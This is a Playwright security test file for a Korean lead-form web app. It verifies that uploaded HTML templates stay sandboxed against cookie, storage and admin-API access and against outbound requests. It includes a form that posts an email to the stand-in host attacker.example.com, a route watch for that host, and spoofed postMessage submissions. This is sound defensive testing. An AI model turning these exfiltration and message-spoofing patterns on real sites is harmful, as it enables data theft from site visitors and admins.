import { expect, type FrameLocator, type Page, test } from "@playwright/test";
import { createCampaignFrom, createLink, loginAsAdmin, publish } from "./admin";
import { formOf, openAsVisitor } from "./visitor";

const ATTEMPTS = ["쿠키", "브라우저 저장소", "관리자 화면 읽기", "관리자 API", "관리자 API 변경", "외부 전송", "새 창", "관리자 화면 이동"];

/** 외부로 나간 요청과 로그아웃 요청을 기록 */
async function watch(page: Page) {
  const leaked: string[] = [];
  await page.context().route(/attacker\.example\.com|\/api\/admin\/auth\/logout/, (route) => {
    leaked.push(route.request().url());
    return route.abort();
  });
  page.on("popup", (popup) => leaked.push(`새 창 ${popup.url()}`));
  return leaked;
}

const BLOCKED = [...ATTEMPTS, "완료"].map((name) => `${name}: 막힘`);

async function expectBlocked(frame: FrameLocator) {
  await expect(frame.locator("#result li")).toHaveText(BLOCKED);
}

/**
 * 주소를 직접 열어도 격리되는지 확인. 관리자 로그인은 유지한 상태.
 * 막힌 폼 전송이 이동 중으로 남아 다음 이동을 취소하므로 새 탭에서 열고, 결과도 이동을 기다리지 않고 읽음
 */
async function expectBlockedWhenOpened(page: Page, url: string, leaked: string[]) {
  const tab = await page.context().newPage();
  tab.on("popup", (popup) => leaked.push(`새 창 ${popup.url()}`));
  await tab.goto(url, { waitUntil: "commit" });
  await expect.poll(() => tab.evaluate(() => Array.from(document.querySelectorAll("#result li"), (item) => item.textContent))).toEqual(BLOCKED);
  await tab.close();
}

test.beforeEach(({ page }) => loginAsAdmin(page));

test("악성 HTML은 등록 전후의 미리보기와 크게 보기에서 모두 격리됨", async ({ page }) => {
  test.setTimeout(90_000);
  const leaked = await watch(page);
  const preview = page.frameLocator('iframe[title="신청 폼 미리보기"]');

  await page.goto("/admin/templates/new");
  await page.locator("#html-file").setInputFiles("fixtures/malicious.html");
  await expectBlocked(preview);
  await page.waitForTimeout(2500);
  expect(leaked).toEqual([]);

  await page.getByRole("button", { name: "등록", exact: true }).click();
  await expect(page).toHaveURL(/\/admin\/templates\/\d+$/);
  await expectBlocked(preview);
  await page.waitForTimeout(2500);
  expect(leaked).toEqual([]);
  await expect(page).toHaveURL(/\/admin\/templates\/\d+$/);

  await page.getByRole("button", { name: "크게 보기" }).click();
  await expectBlocked(page.frameLocator('iframe[title="신청 폼 크게 보기"]'));
  await page.waitForTimeout(2500);
  expect(leaked).toEqual([]);

  const template = new URL(page.url()).pathname.split("/").at(-1);
  const direct = `/api/admin/templates/${template}/preview`;
  await expectBlockedWhenOpened(page, direct, leaked);
  await expectBlockedWhenOpened(page, `${direct}?form=true`, leaked);

  // 캠페인 설정을 전달하는 미리보기도 같은 격리
  await page.goto(`/admin/campaigns/new?template=${template}`);
  await page.getByLabel("캠페인 이름").fill("TEST_악성 HTML");
  await page.getByRole("button", { name: "만들기", exact: true }).click();
  await expect(page.getByRole("button", { name: "공개하기" })).toBeVisible();
  await expectBlocked(preview);
  await page.waitForTimeout(2500);
  await expect(page).toHaveURL(/\/admin\/campaigns\/\d+\/form$/);

  // 공개 폼도 로그인한 상태에서 열어 관리자 정보에 접근할 수 없는지 확인
  await page.reload();
  await page.getByRole("checkbox", { name: "email 필수" }).check();
  await page.getByRole("button", { name: "저장", exact: true }).click();
  await expect(page.getByText("저장했습니다.")).toBeVisible();
  await publish(page);
  const url = await createLink(page, "인스타그램");
  await page.goto(url);
  await expectBlocked(page.frameLocator('iframe[title="신청 폼"]'));
  await page.waitForTimeout(2500);
  expect(page.url()).toBe(url);
  await expectBlockedWhenOpened(page, `/api/public/forms/${url.split("/").at(-1)}/html`, leaked);

  await page.goto("/admin/campaigns");
  await expect(page.getByRole("button", { name: "로그아웃" })).toBeVisible();
  expect(leaked).toEqual([]);
});

test("미리보기에서 신청 버튼을 눌러도 화면이 그대로 유지됨", async ({ page }) => {
  await page.goto("/admin/templates/new");
  await page.locator("#html-file").setInputFiles({
    name: "external-action.html",
    mimeType: "text/html",
    buffer: Buffer.from(`<form action="https://attacker.example.com/form" method="post">
      <input name="email" type="email" value="test@example.com"><button>신청</button></form>`),
  });
  const button = page.frameLocator('iframe[title="신청 폼 미리보기"]').getByRole("button", { name: "신청" });
  await button.click();
  await page.waitForTimeout(1000);
  await expect(button).toBeVisible();
});

test("신청 폼이 아닌 다른 창이나 iframe이 보낸 신청 메시지는 저장하지 않음", async ({ page, browser }) => {
  await createCampaignFrom(page, `TEST_다른 창 메시지 ${Date.now()}`, `<form><label>이메일<input name="email" type="email" required></label><button>신청</button></form>`);
  await publish(page);
  const visitor = await openAsVisitor(browser, await createLink(page, "X"));
  await expect(formOf(visitor).getByRole("button", { name: "신청" })).toBeVisible();
  const sent: string[] = [];
  visitor.on("request", (request) => {
    if (request.url().endsWith("/submissions")) sent.push(request.postDataJSON().answers.email[0]);
  });
  // 메시지가 실제로 도착한 뒤에 확인하도록 기록
  await visitor.evaluate(() => {
    const received: string[] = [];
    Object.assign(window, { received });
    window.addEventListener("message", ({ data }) => data?.type === "leadmagnet:submit" && received.push(data.answers.email[0]));
  });
  const received = () => visitor.evaluate(() => (window as unknown as { received: string[] }).received.toSorted());
  const messageFrom = (name: string) => ({ type: "leadmagnet:submit", answers: { email: [`${name}@example.com`] }, privacyAgreed: true, marketingAgreed: false });

  // 신청 폼과 똑같이 격리되어 origin도 같은 다른 iframe
  await visitor.evaluate((message) => {
    const frame = document.createElement("iframe");
    frame.setAttribute("sandbox", "allow-scripts");
    frame.srcdoc = `<script>parent.postMessage(${JSON.stringify(message)}, "*")</script>`;
    document.body.append(frame);
  }, messageFrom("other-frame"));
  // 도착하기 전에 새 창을 열면 Chrome에서 이 메시지가 빠질 수 있어 먼저 확인
  await expect.poll(received).toEqual(["other-frame@example.com"]);
  // 신청 화면에서 열린 다른 창
  const opened = visitor.waitForEvent("popup");
  await visitor.evaluate(() => void window.open("about:blank"));
  const popup = await opened;
  await popup.evaluate((message) => (window.opener as Window).postMessage(message, "*"), messageFrom("other-window"));

  await expect.poll(received).toEqual(["other-frame@example.com", "other-window@example.com"]);
  await visitor.waitForTimeout(1000);
  expect(sent).toEqual([]);
  await expect(formOf(visitor).getByRole("button", { name: "신청" })).toBeVisible();

  await page.getByRole("link", { name: "신청자", exact: true }).click();
  await expect(page.getByText("아직 신청자가 없습니다")).toBeVisible();

  // 같은 모양의 메시지도 신청 폼의 iframe이 보내면 신청. 1분 신청 횟수를 쓰지 않도록 서버 대신 응답
  await visitor.route("**/submissions", (route) => route.fulfill({ status: 201, json: { alreadySubmitted: false, completionMessage: "완료", resourceUrl: null } }));
  const form = await (await visitor.locator('iframe[title="신청 폼"]').elementHandle())!.contentFrame();
  await form!.evaluate((message) => parent.postMessage(message, "*"), messageFrom("real-form"));
  await expect(visitor.getByRole("heading", { name: "신청이 완료되었습니다" })).toBeVisible();
  expect(sent).toEqual(["real-form@example.com"]);
});
